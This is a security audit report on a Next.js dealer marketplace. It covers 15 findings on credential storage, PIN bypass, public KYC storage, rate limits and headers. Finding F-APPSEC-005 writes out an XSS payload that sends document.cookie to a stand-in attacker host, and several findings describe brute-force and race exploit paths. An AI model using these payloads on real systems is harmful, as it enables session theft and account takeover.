# Application Security Audit Report — TRADe (`e:\Mobile-Service`)

**Auditor:** Principal Application Security Engineer  
**Date:** 2026-12-10  
**Scope:** Full source & config review of `src/`, `prisma/schema.prisma`, `scripts/ensure-db.mjs`, `next.config.ts`, `package.json`. No production systems or `.env` secrets were accessed.

---

## 1. Executive Summary

| Severity | Count | Pilot-OK: N |
|---|---|---|
| **P0 (Launch Blocker)** | 3 | 3 |
| **P1 (Fix Before Public Launch)** | 7 | 4 |
| **P2 (30–60 Days)** | 4 | 0 |
| **P3 (Backlog)** | 1 | 0 |
| **Total** | **15** | **7** |

**Top 3 Launch Blockers:**
1. **F-APPSEC-001 (P0):** Reversible plaintext password & Portal PIN storage (`passwordEnc`, `portalPinEnc`) decrypted and returned in Admin APIs (`GET /api/admin/users`, `/api/admin/delivery-partners`, `/api/admin/super-admins`).
2. **F-APPSEC-002 (P0):** Display-mode Portal PIN bypass — `trade_dealer_unlocked` cookie is never checked on any server route/API, `POST /api/auth/portal-pin` (`action: "setup"`) overwrites an existing PIN without verifying the old PIN, and `/api/catalog/search` leaks wholesale prices in Display mode.
3. **F-APPSEC-003 (P0):** Public Supabase Storage bucket (`public: true`) & permanent public URLs for all uploads (KYC/return/condition photos), plus 5 MB upload limit exceeding Vercel's 4.5 MB cap.

---

## 2. Attack-Surface Map

No `"use server"` server actions exist in `src/`. All state-changing and data endpoints are Next.js App Router Route Handlers (`src/app/api/**`) plus `src/proxy.ts` (edge/request gate).

| Route / Entry | Methods | Auth Required | Role(s) Allowed | Ownership Check | Input Validation | Rate Limit | Data Touched |
|---|---|---|---|---|---|---|---|
| `src/proxy.ts` | Page requests | Cookie presence only | Any cookie | None (UI gate only) | N/A | None | Redirects to `/login`, `/admin/login`, `/delivery/login` |
| `/api/health` | `GET` | None | Public | N/A | N/A | None | `SELECT 1` DB check |
| `/api/openapi.json` | `GET` | None | Public | N/A | N/A | None | Static OpenAPI spec |
| `/api/cron/subscriptions` | `POST` | `Bearer CRON_SECRET` | System/Worker | N/A | Header check | None | `Subscription`, `Notification` |
| `/api/auth/login` | `POST` | None (+ Turnstile if set) | All | N/A | Zod (`loginSchema`) | In-memory (15/min/IP) | `User`, `Subscription` |
| `/api/auth/logout` | `POST` | None | Any | N/A | Optional JSON | None | Clears portal cookie(s) |
| `/api/auth/me` | `GET` | Optional (`ms_session`) | `USER`, `OWNER`, `SUPER_ADMIN` | Self | N/A | None | `User`, `Subscription` |
| `/api/auth/accept-welcome` | `POST` | `requireUserApi` | `USER`, Admin | Self | `accepted === true` | None | `User.acceptedTermsAt` |
| `/api/auth/portal-pin` | `POST` | `requireUserApi` | `USER`, Admin | Self | Zod (`pinSchema`) | **None** | `User.portalPinHash`, `portalPinEnc` |
| `/api/catalog/search` | `GET` | `requireActiveUserApi` | Active `USER`, Admin | Excludes own listings | Query `q` | None | `Product`, `Brand`, `ProductImage` |
| `/api/specs` | `GET` | `requireActiveUserApi` | Active `USER`, Admin | N/A | Query `brandId`, `q` | None | `MobileSpec`, `Brand` |
| `/api/geocode` | `GET` | `requireActiveUserApi` | Active `USER`, Admin | N/A | `Number.isFinite` on lat/lng | None | External (`ipapi.co`, `nominatim`) |
| `/api/notifications` | `GET`, `PATCH` | `requireUserApi` | `USER`, Admin | `userId === auth.user.id` | None | None | `Notification` |
| `/api/account/location` | `PATCH` | `requireUserApi` | `USER`, Admin | Self | Zod (`locationSchema`) | None | `User` (address, lat/lng, `googleMapsUrl`) |
| `/api/orders` | `GET`, `POST` | `requireActiveUserApi` | Active `USER`, Admin | `GET`: buyer/seller; `POST`: checks `portalPin` if set | Zod (`createOrderSchema`) | **None** | `Order`, `Product`, `OrderEvent`, `LedgerEntry`, `Notification` |
| `/api/orders/[id]/otp` | `GET` | `requireActiveUserApi` | Active `USER`, Admin | `PICKUP`: seller; `HANDOVER`: buyer | `type` enum | None | `Order` (decrypts OTP) |
| `/api/orders/[id]/cancel` | `POST` | `requireActiveUserApi` | Buyer or Admin | `buyerId === user.id` or Admin | Zod (`cancelSchema`) | None | `Order`, `Product`, `OrderEvent`, `Notification` |
| `/api/orders/[id]/return` | `POST` | `requireActiveUserApi` | Active `USER` (Buyer) | `buyerId === user.id` | Zod (`returnSchema`) | None | `Order`, `OrderEvent`, `Notification` |
| `/api/seller/listings` | `POST` | `requireActiveUserApi` | Active `USER`, Admin | Self (+ `portalPin` if set) | Zod (`listingSchema`) | **None** | `Product`, `ProductImage`, `Notification` |
| `/api/seller/listings/[id]` | `PATCH`, `DELETE` | `requireActiveUserApi` | Owner or Admin | `sellerId === user.id` or Admin | Zod (`listingSchema` on `PATCH`) | None | `Product`, `ProductImage` |
| `/api/upload` | `POST` | `requireActiveUserApi` or `requireDeliveryApi` | Active `USER`, Admin, `DELIVERY` | N/A | Magic bytes + 5 MB cap | None | Supabase `trade-uploads` or `public/uploads/` |
| `/api/upload/[...path]` | `GET` | **None** | Public | Path traversal check | Ext allowlist | None | Local `public/uploads/` |
| `/api/delivery/status` | `POST` | `requireDeliveryApi` | `DELIVERY` | Self | Zod (`isOnline: boolean`) | None | `User.isOnline` |
| `/api/delivery/profile` | `PATCH` | `requireDeliveryApi` | `DELIVERY` | Self | Zod (`profileSchema`) | None | `User` (`name`, `phone`) |
| `/api/delivery/orders/[id]/accept` | `POST` | `requireDeliveryApi` | `DELIVERY` | `deliveryPartnerId === user.id` | None | None | `Order`, `OrderEvent`, `Notification` |
| `/api/delivery/orders/[id]/verify` | `POST` | `requireDeliveryApi` | `DELIVERY` | `deliveryPartnerId === user.id` | Zod (`verifySchema`) | **Non-atomic 5-try** | `Order`, `OtpVerification`, `OrderEvent`, `Notification` |
| `/api/delivery/orders/[id]/return-pickup` | `POST` | `requireDeliveryApi` | `DELIVERY` | `returnDeliveryPartnerId === user.id` | Zod (`returnPickupSchema`) | **Non-atomic 5-try** | `Order`, `OtpVerification`, `OrderEvent`, `Notification` |
| `/api/admin/users` | `GET`, `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | N/A | Zod (`createUserSchema`) | None | `User` (decrypts `passwordEnc`), `Subscription` |
| `/api/admin/users/[id]/password` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | Target `accountType === USER` | Zod (`resetSchema`) | None | `User` (`passwordHash`, `passwordEnc`) |
| `/api/admin/users/[id]/portal-pin` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | Target `accountType === USER` | Zod (`pinSchema`) | None | `User` (`portalPinHash`, `portalPinEnc`) |
| `/api/admin/users/[id]/location` | `PATCH` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | Target `accountType === USER` | Zod (`locationSchema`) | None | `User` |
| `/api/admin/users/[id]/subscription` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | Target `accountType === USER` | Zod (`subscriptionActionSchema`) | None | `User`, `Subscription`, `SubscriptionRenewal` |
| `/api/admin/delivery-partners` | `GET`, `POST`, `PATCH` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | Target `DELIVERY` | Zod | None | `User` (decrypts `passwordEnc`) |
| `/api/admin/listings` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | N/A | Zod (`listingSchema`) | None | `Product`, `ProductImage` |
| `/api/admin/listings/[id]` | `PATCH`, `DELETE` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | N/A | Zod (`listingSchema` / `statusSchema`) | None | `Product`, `ProductImage`, `Notification` |
| `/api/admin/orders/[id]` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | N/A | Zod (`orderActionSchema`) | **Non-atomic 5-try** | `Order`, `OtpVerification`, `OrderEvent`, `Notification` |
| `/api/admin/orders/[id]/return` | `POST` | `requireAdminApi` | `OWNER`, `SUPER_ADMIN` | N/A | Zod (`adminReturnSchema`) | None | `Order`, `OrderEvent`, `Notification` |
| `/api/admin/super-admins` | `GET`, `POST`, `PATCH` | `requireOwnerApi` | `OWNER` only | N/A | Zod | None | `User` (decrypts `passwordEnc` for OWNER & SUPER_ADMIN) |
| `/api/admin/clean-inventory` | `POST` | `requireOwnerApi` | `OWNER` only | N/A | `confirm === "CLEAN_INVENTORY"` | None | Deletes all non-owner data |
| `/api/admin/seed-real` | `POST` | `requireOwnerApi` | `OWNER` only | N/A | `confirm === "SEED_REAL_3"` | None | Replaces catalog |

---

## 3. Role × Endpoint Access Matrix

| Endpoint Group | Unauth | Display Mode (Dealer w/o PIN) | Dealer (`USER`) | Rider (`DELIVERY`) | `SUPER_ADMIN` | `OWNER` |
|---|---|---|---|---|---|---|
| `/api/catalog/search`, `/api/specs`, `/api/geocode` | 401 | **200 (Leaks price)** | 200 | 401 | 200 | 200 |
| `/api/orders` (`GET`, `POST`), `/api/seller/listings` | 401 | **200 on GET** / PIN on POST | 200 | 401 | 200 | 200 |
| `/api/orders/[id]/cancel`, `return`, `otp` | 401 | **200 (no PIN gate)** | 200 (own) / 403 | 401 | 403 (`otp`/`return`) / 200 (`cancel`) | 403 (`otp`/`return`) / 200 (`cancel`) |
| `/api/upload` | 401 | **200 (no PIN gate)** | 200 | 200 | 200 | 200 |
| `/api/delivery/*` | 401 | 401 | 401 | 200 (assigned) / 403 | 401 | 401 |
| `/api/admin/users/*`, `listings/*`, `orders/*`, `delivery-partners` | 401 | 401 | 401 | 401 | 200 | 200 |
| `/api/admin/super-admins`, `clean-inventory`, `seed-real` | 401 | 401 | 401 | 401 | 403 | 200 |

---

## 4. Findings (Sorted by Severity)

### F-APPSEC-001 — Reversible Plaintext Password & Portal PIN Storage (`passwordEnc`, `portalPinEnc`)
Severity: P0 · Type: Bug / Design gap · Confidence: High · Pilot-OK: N  
Hypothesis: H-14 → CONFIRMED  
Evidence:
- `prisma/schema.prisma:88-94`: `User` model has `portalPinEnc String?` and `passwordEnc String?`.
- `src/app/api/admin/users/route.ts:138,272`: `POST` encrypts raw password with `encryptOtp(rawPassword)`; `GET` decrypts and returns `password: safeDecryptOtp(passwordEnc)` for all dealers.
- `src/app/api/admin/delivery-partners/route.ts:67,140`: Same for all delivery partners.
- `src/app/api/admin/super-admins/route.ts:67,71,130,177`: Same for all `OWNER` and `SUPER_ADMIN` accounts.
- `src/app/api/auth/portal-pin/route.ts:47,50` & `src/app/api/admin/users/[id]/portal-pin/route.ts:52`: Stores `portalPinEnc: encryptOtp(pin)`.

Impact: Any database dump, SQL read access, or `AUTH_SECRET` leak compromises **every** user, rider, super-admin, and owner password and Portal PIN in plaintext. Any compromised admin session can immediately read all dealer/rider credentials; any compromised Owner session reads all Admin/Owner passwords.  
Failure/exploit path:
1. Attacker obtains a read-only DB backup or `SUPER_ADMIN` session.
2. Calls `GET /api/admin/users` or `GET /api/admin/delivery-partners` (or decrypts `passwordEnc` using `AUTH_SECRET`).
3. Obtains plaintext passwords for all dealers and riders and logs in as any of them.  
Fix (concept): Drop `passwordEnc` and `portalPinEnc` columns from `User` and `GET` responses. Use one-way `bcrypt` hashes (`passwordHash`, `portalPinHash`) only; admin password resets should return a one-time generated reset link/temporary password shown once at reset time and force `tokenVersion` increment.  
Verify by: Grep `passwordEnc|portalPinEnc` returns 0 matches; `GET /api/admin/users` and `GET /api/admin/super-admins` omit `password` field.

---

### F-APPSEC-002 — Display-Mode Portal PIN Bypass & Wholesale Price Exposure
Severity: P0 · Type: Bug / Design gap · Confidence: High · Pilot-OK: N  
Hypothesis: H-10, H-11 → CONFIRMED  
Evidence:
- `src/app/api/auth/portal-pin/route.ts:45-62`: `action: "setup"` unconditionally overwrites `portalPinHash` and sets `trade_dealer_unlocked=1` without checking if a PIN is already set or verifying the old PIN.
- Codebase search for `trade_dealer_unlocked` across `src/`: 0 reads anywhere! Neither `src/app/mobiles/page.tsx`, `src/app/api/catalog/search/route.ts`, `src/app/api/orders/route.ts`, `src/app/api/seller/listings/[id]/route.ts`, nor `src/app/api/orders/[id]/otp/route.ts` checks `trade_dealer_unlocked`.
- `src/app/api/catalog/search/route.ts:57`: Always returns `price: p.price` even when called from Customer Display (`/`).

Impact: A walk-in customer using a dealer's kiosk/tablet in Customer Display mode can (a) view wholesale prices in `/api/catalog/search` via DevTools, (b) navigate directly to `/mobiles`, `/orders/[id]`, `/sell`, or `/account` to view orders, OTPs, and edit/delete listings without ever entering a PIN, and (c) call `POST /api/auth/portal-pin` with `{"action":"setup","pin":"1234"}` to overwrite the dealer's PIN and place COD orders or create listings.  
Failure/exploit path:
1. Dealer opens Customer Display (`/`) on shop tablet for a walk-in customer.
2. Customer opens `/mobiles` in browser bar (or calls `POST /api/auth/portal-pin` with `action: "setup"`).
3. Customer bypasses Display mode completely, views wholesale prices, and can place orders or modify listings.  
Fix (concept): (1) Bind `trade_dealer_unlocked` to a signed JWT/HMAC containing `sub` + `tokenVersion` + short TTL, and enforce it in a server guard on all dealer pages and APIs; (2) Reject `action: "setup"` if `portalPinHash` already exists (require current PIN or admin reset); (3) Omit `price` from `/api/catalog/search` when `trade_dealer_unlocked` is absent/invalid.  
Verify by: Unauthenticated/Display-mode request to `/mobiles`, `/api/orders`, or `/api/catalog/search` returns 403 or omits `price`; `POST /api/auth/portal-pin` with `action: "setup"` returns 409 when PIN already exists.

---

### F-APPSEC-003 — Public Supabase Storage Bucket & Unauthenticated File Serving for KYC/Order Photos
Severity: P0 · Type: Design gap · Confidence: High · Pilot-OK: N  
Hypothesis: H-18 → CONFIRMED  
Evidence:
- `src/backend/lib/integrations.ts:32`: `await supabase.storage.createBucket(bucket, { public: true });`
- `src/backend/lib/integrations.ts:46-50`: `supabase.storage.from(bucket).getPublicUrl(params.objectPath)` returns permanent unauthenticated public URLs.
- `src/app/api/upload/route.ts:98-104` & `src/app/api/upload/[...path]/route.ts:12-49`: Local fallback writes to `public/uploads/catalog/` and serves via unauthenticated `GET /api/upload/[...path]` with `Cache-Control: public, max-age=31536000, immutable`.

Impact: Aadhaar/ID proof photos, shop photos, rider live selfies, billing receipts, and return condition photos uploaded via `/api/upload` are publicly accessible to anyone with the URL (no expiry, no auth check, no access logging). Additionally, on Vercel serverless, the local filesystem fallback is ephemeral and fails in production if `SUPABASE_SERVICE_ROLE_KEY` is missing.  
Failure/exploit path:
1. Rider or dealer uploads KYC/return/condition photo via `POST /api/upload`.
2. Storage returns a permanent public URL on `trade-uploads` (or `/api/upload/catalog/...`).
3. Anyone who obtains or scrapes the URL from logs, browser history, or order pages can download sensitive KYC/ID images indefinitely.  
Fix (concept): Make `trade-uploads` bucket private (`public: false`), separate sensitive KYC/order-proof prefixes from catalog photos, and issue short-lived signed URLs (`createSignedUrl`) after server-side auth/ownership checks. Fail closed (503) in production if Supabase Storage is unconfigured instead of writing to local disk.  
Verify by: Direct unauthenticated `GET` to Supabase object URL returns 400/403; `GET /api/upload/[...path]` requires auth or is disabled in production.

---

### F-APPSEC-004 — No Brute-Force Lockout on 4–6 Digit Portal PIN
Severity: P1 · Type: Missing capability · Confidence: High · Pilot-OK: N  
Hypothesis: H-11 → CONFIRMED  
Evidence:
- `src/app/api/auth/portal-pin/route.ts:71-74`: Verifies 4–6 digit PIN with no attempt counter, no lockout, and no rate limit.
- `src/app/api/orders/route.ts:97-104` & `src/app/api/seller/listings/route.ts:34-41`: Both accept `portalPin` and verify against `portalPinHash` with zero rate limit or lockout.

Impact: A 4-digit PIN has only 10,000 combinations. An attacker with a dealer's `ms_session` cookie (or physical access to a Display-mode device) can brute-force the PIN in minutes across `/api/auth/portal-pin`, `/api/orders`, or `/api/seller/listings`.  
Failure/exploit path:
1. Attacker scripts `POST /api/auth/portal-pin` (`action: "verify"`) iterating `0000`–`9999`.
2. No 429 or account lockout triggers.
3. Attacker discovers the PIN and unlocks the Dealer Portal.  
Fix (concept): Add DB-backed `portalPinAttempts` + `portalPinLockedUntil` (e.g., lock for 15 min or require admin reset after 5 failed attempts) using atomic conditional updates across all endpoints that verify `portalPin`.  
Verify by: 6th consecutive wrong PIN attempt returns 429 and locks further attempts even on valid PIN until expiry/reset.

---

### F-APPSEC-005 — Stored XSS via Unvalidated `googleMapsUrl` Scheme (`javascript:` URL)
Severity: P1 · Type: Bug · Confidence: High · Pilot-OK: N  
Hypothesis: Baseline injection check  
Evidence:
- `src/app/api/account/location/route.ts:8-13` & `src/app/api/admin/users/route.ts:30` & `src/app/api/admin/users/[id]/location/route.ts:8-13`: `googleMapsUrl` is validated with `z.string().trim().url(...)`, which in Zod accepts `javascript:` and `data:` schemes.
- `src/backend/lib/maps.ts:20-24,44`: `buildGoogleMapsDirectionsUrl` returns `raw` verbatim if `raw.includes("/maps/dir/")` or at fallback `return raw || null`.
- `src/app/delivery/orders/[id]/page.tsx:77-80` renders `pickupMap` / `dropMap` into `<a href={...}>`.

Impact: A malicious dealer can set `googleMapsUrl` to `javascript:fetch('https://attacker/?c='+document.cookie)//maps/dir/`. When a delivery partner or admin clicks the directions link, arbitrary JS executes in the Delivery/Admin origin context.  
Failure/exploit path:
1. Malicious dealer calls `PATCH /api/account/location` with `googleMapsUrl: "javascript:alert(1)//maps/dir/"`.
2. Rider opens assigned order `/delivery/orders/[id]` and clicks "Directions".
3. Script executes in the rider's browser session.  
Fix (concept): Enforce `https:` protocol and allowlist `google.com` / `maps.app.goo.gl` / `goo.gl` hostnames in Zod and `buildGoogleMapsDirectionsUrl` (reject non-HTTPS URLs).  
Verify by: `PATCH /api/account/location` with `javascript:alert(1)//maps/dir/` returns 400.

---

### F-APPSEC-006 — Cross-Portal Cookie Reachability & Shared Origin Without MFA
Severity: P1 · Type: Design gap · Confidence: High · Pilot-OK: Y (with manual oversight)  
Hypothesis: H-13 → CONFIRMED  
Evidence:
- `src/backend/lib/auth.ts:139-145`: All three portal cookies (`ms_session`, `ms_admin_session`, `ms_delivery_session`) are set with `path: "/"` on the same origin.
- `src/backend/lib/auth.ts:167-173`: `getVerifiedSession("admin")` checks `[ADMIN_SESSION_COOKIE_NAME, SESSION_COOKIE_NAME]`; `getVerifiedSession("delivery")` checks `[DELIVERY_SESSION_COOKIE_NAME, SESSION_COOKIE_NAME]`; `getVerifiedSession("user")` checks `[SESSION_COOKIE_NAME, ADMIN_SESSION_COOKIE_NAME]`.
- `src/proxy.ts:23-35`: Allows `ms_session` to pass `/admin` and `/delivery` proxy checks.
- No MFA exists for `OWNER` or `SUPER_ADMIN` accounts.

Impact: An `OWNER`/`SUPER_ADMIN` session (`ms_admin_session`) is accepted on the dealer portal, and any `ms_session` cookie issued to an admin/delivery user works on `/admin` or `/delivery`. Combined with no MFA, a single XSS or credential compromise grants full back-office access.  
Failure/exploit path:
1. Admin signs in; `ms_admin_session` (`path: "/"`) is sent on all routes including `/`.
2. Any XSS or session leak on `/` exposes admin privileges.  
Fix (concept): Remove cross-portal fallback in `getVerifiedSession` (strictly 1 cookie per portal), bind `portal` claim inside the JWT, and add TOTP/WebAuthn MFA for `OWNER` and `SUPER_ADMIN`.  
Verify by: `ms_admin_session` is rejected on user APIs and `ms_session` is rejected on `/api/admin/*`.

---

### F-APPSEC-007 — Race Condition in 5-Try OTP Cap & Non-Constant-Time Return OTP Compare
Severity: P1 · Type: Bug · Confidence: High · Pilot-OK: Y  
Hypothesis: H-17 → PARTIAL  
Evidence:
- `src/app/api/delivery/orders/[id]/verify/route.ts:69-97,192-220`: Reads `order.pickupOtpAttempts` (or `handoverOtpAttempts`), checks `>= 5`, then updates `pickupOtpAttempts: nextAttempts` (`order.pickupOtpAttempts + 1`) in a separate transaction after `verifyOtpCode`.
- `src/app/api/admin/orders/[id]/route.ts:230-260`: Same non-atomic read-then-write pattern.
- `src/app/api/delivery/orders/[id]/return-pickup/route.ts:65-91`: Checks `returnPickupOtpAttempts >= 5` before incrementing; line 73 skips expiry check if `returnPickupOtpExpiresAt` is `null`; line 86 uses `expectedOtp !== parsed.data.otp` instead of `verifyOtpCode` (`timingSafeEqual`).

Impact: Concurrent requests bypass the 5-attempt cap (e.g., 20 parallel guesses when `attempts === 0` all pass the pre-check), enabling faster OTP guessing by a colluding/malicious rider.  
Failure/exploit path:
1. Assigned rider sends 20 concurrent `POST /api/delivery/orders/[id]/verify` requests with different 6-digit guesses.
2. All 20 read `pickupOtpAttempts === 0` before any transaction commits.
3. All 20 are evaluated instead of locking after 5.  
Fix (concept): Atomically increment `attempts` first with `prisma.order.updateMany({ where: { id, pickupOtpAttempts: { lt: 5 } }, data: { pickupOtpAttempts: { increment: 1 } } })`; abort with 429 if `count === 0`. Use `verifyOtpCode` and require non-null `returnPickupOtpExpiresAt` in `return-pickup`.  
Verify by: Concurrency test sending 10 parallel wrong OTPs results in exactly 5 attempts recorded and 5 `429` responses.

---

### F-APPSEC-008 — In-Memory Rate Limiter & Fail-Open Turnstile in Production
Severity: P1 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: H-12, H-22 → CONFIRMED  
Evidence:
- `src/backend/lib/rate-limit.ts:1-31`: `const buckets = new Map<string, ...>()` — process-local in-memory `Map` with no shared store and no pruning.
- `src/backend/lib/turnstile.ts:5-8`: `if (!secret) return { ok: true, skipped: true };` — fails open in production if `TURNSTILE_SECRET_KEY` is missing or misconfigured.

Impact: On Vercel serverless, each function instance has an isolated memory Map; credential-stuffing bots hitting `/api/auth/login` bypass the 15/min/IP limit across instances. If `TURNSTILE_SECRET_KEY` is omitted in prod, bot protection is silently disabled.  
Failure/exploit path:
1. Bot sends high-rate login requests to `/api/auth/login` across Vercel serverless instances.
2. Per-instance `Map` resets on cold starts / different instances, allowing brute-force/stuffing.  
Fix (concept): Back `checkRateLimit` with Upstash Redis (or Supabase/Postgres rate-limit table). In `verifyTurnstileToken`, fail closed (`503`) when `NODE_ENV === "production"` and `TURNSTILE_SECRET_KEY` is unset.  
Verify by: Rate limit persists across separate serverless invocations; Turnstile rejects logins in prod if secret is unset.

---

### F-APPSEC-009 — Upload Limit (5 MB) Exceeds Vercel 4.5 MB Function Body Cap
Severity: P1 · Type: Bug · Confidence: High · Pilot-OK: Y  
Hypothesis: H-19 → CONFIRMED  
Evidence:
- `src/app/api/upload/route.ts:12`: `const MAX_BYTES = 5 * 1024 * 1024;` (5 MB).
- Brief §6 F2: Vercel Functions default request-body limit is 4.5 MB (`413 FUNCTION_PAYLOAD_TOO_LARGE`).

Impact: Modern smartphone photos (often 4.5–12 MB) uploaded by dealers or riders fail with an unhandled Vercel `413` error before reaching `/api/upload`.  
Fix (concept): Lower server body cap to `4 * 1024 * 1024` (or use direct-to-Supabase presigned upload URLs from the client, keeping server-side validation/EXIF handling as needed).  
Verify by: Uploading a 4.6 MB image via presigned URL succeeds without hitting Vercel's 4.5 MB proxy limit.

---

### F-APPSEC-010 — Low-Entropy Personalised Passwords & No Session Invalidation on Password Reset
Severity: P1 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: AuthN review  
Evidence:
- `src/backend/lib/security.ts:74-94`: `generatePersonalisedPassword(ownerName, shopName)` generates `${prefix}@${initials}${digits}#` where `digits = crypto.randomInt(10, 100)` — only **90 possible passwords** (~6.5 bits of entropy) if the dealer's name and shop name are known!
- `src/app/api/admin/users/[id]/password/route.ts:44-50` & `src/app/api/admin/super-admins/route.ts:173-179`: Password resets do NOT increment `tokenVersion`, so existing stolen sessions remain valid for up to 7 days.

Impact: Anyone who knows a dealer's name and shop name (both visible on orders/listings) can guess their auto-generated password in at most 90 tries. Furthermore, resetting a compromised user's or admin's password does not revoke active sessions.  
Failure/exploit path:
1. Attacker knows seller's `name` and `shopName` from an order or public shop info.
2. Computes `${First}@${Initials}10#` .. `99#` (90 candidates) and logs in.  
Fix (concept): Replace `generatePersonalisedPassword` with `generateSecurePassword(12)` (already in `security.ts`). Increment `tokenVersion` on every password reset.  
Verify by: Auto-generated passwords have >= 64 bits of entropy; `tokenVersion` increments on password reset.

---

### F-APPSEC-011 — Missing `Content-Security-Policy` (CSP) & `Strict-Transport-Security` (HSTS) Headers
Severity: P2 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: H-22 → PARTIAL  
Evidence:
- `next.config.ts:14-29`: Sets `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, and `Permissions-Policy`, but omits `Content-Security-Policy` and `Strict-Transport-Security`.

Impact: Without CSP, any XSS (such as F-APPSEC-005) can load arbitrary external scripts or exfiltrate data freely. Without HSTS, first-visit HTTP connections are vulnerable to SSL-stripping on public Wi-Fi/4G.  
Fix (concept): Add `Strict-Transport-Security: max-age=31536000; includeSubDomains` and a baseline `Content-Security-Policy` (`default-src 'self'`, allowlisting Leaflet/OSM tiles, Supabase Storage, and Turnstile).  
Verify by: `curl -I` on `/` includes `Content-Security-Policy` and `Strict-Transport-Security`.

---

### F-APPSEC-012 — Account State Enumeration in Login Responses
Severity: P2 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: AuthN review  
Evidence:
- `src/app/api/auth/login/route.ts:83-129`: After password verification, returns distinct 403 messages for deactivated accounts (`"Account is deactivated"`), wrong portal (`"Admin portal requires..."`), and expired subscription (`"Your 30-day shop subscription has expired..."`).

Impact: Credential-stuffing attackers with valid/leaked passwords learn account roles (Admin vs Delivery vs Dealer) and subscription status.  
Fix (concept): Return a generic 403/401 message for wrong-portal logins, or restrict role-specific hints.  
Verify by: Wrong-portal login returns generic invalid-credentials/access-denied error.

---

### F-APPSEC-013 — Destructive Ops Endpoints (`/api/admin/clean-inventory`, `/api/admin/seed-real`) Shipped in Production
Severity: P2 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: H-15 → PARTIAL  
Evidence:
- `src/app/api/admin/clean-inventory/route.ts:10-60`: Gated by `requireOwnerApi()` + `confirm: "CLEAN_INVENTORY"`; deletes all orders, products, ledger entries, subscriptions, and non-owner users.
- `src/app/api/admin/seed-real/route.ts:11-32`: Gated by `requireOwnerApi()` + `confirm: "SEED_REAL_3"`.

Impact: One compromised `OWNER` session (especially without MFA) or mistaken API call permanently wipes all live marketplace data.  
Fix (concept): Disable both endpoints in production (`if (process.env.NODE_ENV === "production" && process.env.ENABLE_DESTRUCTIVE_OPS !== "true") return 404/403`), or move to offline CLI scripts.  
Verify by: `POST /api/admin/clean-inventory` returns 403/404 in production builds.

---

### F-APPSEC-014 — Unauthenticated `/api/openapi.json` Exposes Internal Route Map (and Lists Non-Existent `GET /api/seller/listings`)
Severity: P2 · Type: Design gap · Confidence: High · Pilot-OK: Y  
Hypothesis: H-16 → PARTIAL  
Evidence:
- `src/app/api/openapi.json/route.ts:3-109`: Publicly accessible without auth; documents `/api/cron/subscriptions`, `/api/orders/{id}/otp`, `/api/upload`, and lists `GET /api/seller/listings` (which does not exist in `src/app/api/seller/listings/route.ts`).

Impact: Aids automated reconnaissance of API endpoints.  
Fix (concept): Gate `/api/openapi.json` behind `requireAdminApi()` or `NODE_ENV !== "production"`.  
Verify by: Unauthenticated `GET /api/openapi.json` returns 401/404 in production.

---

### F-APPSEC-015 — Supply-Chain: 4 High-Severity Advisories in `prisma` CLI Tooling
Severity: P3 · Type: Bug · Confidence: High · Pilot-OK: Y  
Hypothesis: H-22 → PARTIAL  
Evidence:
- `npm audit --omit=dev --audit-level=high`: Reports 4 high-severity advisories (`deepmerge-ts <8.0.0` GHSA-ggr8-5vv4-36mx, `effect <=3.22.0` GHSA-7589-6fvf-x4pw) via `@prisma/config` -> `prisma` (`^6.19.3`).

Impact: Low runtime risk since `@prisma/config` is CLI/build tooling, not request-handling runtime, but should be tracked for Prisma 7 upgrade.  
Fix (concept): Plan upgrade to `prisma@7.x` when ready for breaking changes.  
Verify by: `npm audit --omit=dev --audit-level=high` exits 0.

---

## 5. Verified GOOD Controls

- **H-21 REFUTED (Buyer Details Lock):** `src/app/delivery/page.tsx:60-88` and `src/app/delivery/orders/[id]/page.tsx:71-80` enforce `canSeeBuyerDetails` / `pickupDone` (`pickupVerifiedAt` or `COLLECTED`/`HANDOVER_PENDING`/`COMPLETED`) server-side before passing buyer shop, name, phone, address, or map URL to client components.
- **H-20 REFUTED (No Browser Supabase DB Access):** `@supabase/supabase-js` is used only server-side in `src/backend/lib/integrations.ts` with `SUPABASE_SERVICE_ROLE_KEY` for Storage; no browser Supabase client or `NEXT_PUBLIC_SUPABASE_*` DB queries exist in `src/`.
- **OTP Ownership & No-Store:** `src/app/api/orders/[id]/otp/route.ts:29-80` strictly checks `sellerId === auth.user.id` for `PICKUP` and `buyerId === auth.user.id` for `HANDOVER`, and sets `Cache-Control: no-store`.
- **Cron Secret Timing-Safe Check:** `src/app/api/cron/subscriptions/route.ts:7-32` fails closed (503) if `CRON_SECRET` is unset and uses `crypto.timingSafeEqual` on the Bearer token.
- **Password Hashing & JWT Validation:** `src/backend/lib/auth.ts:82-132,236-238` uses `bcryptjs` cost 12, pins `algorithms: ["HS256"]`, requires `AUTH_SECRET` in production, and checks `isActive`, `tokenVersion`, and `accountType` against the DB on every `getCurrentUser()` call.
- **Magic-Byte Upload Validation & Path Traversal Guard:** `src/app/api/upload/route.ts:14-40` validates JPG/PNG/WebP magic bytes; `src/app/api/upload/[...path]/route.ts:21-30` resolves canonical paths and blocks `..` traversal.
- **Owner-Only Pages:** `src/app/admin/reports/page.tsx:17-20` and `src/app/admin/super-admins/page.tsx:14-17` enforce `accountType === "OWNER"` server-side.

---

## 6. Could Not Verify (Requires Live Environment / Infra Access)

- **Supabase Postgres RLS policies:** `prisma/schema.prisma` does not define RLS policies. If Supabase Data API (PostgREST) is enabled on the project with the anon key, table-level RLS must be verified directly in Supabase Dashboard/SQL.
- **Production `.env` values:** Whether `AUTH_SECRET`, `CRON_SECRET`, `TURNSTILE_SECRET_KEY`, and `SUPABASE_SERVICE_ROLE_KEY` are set with strong values in Vercel Production.
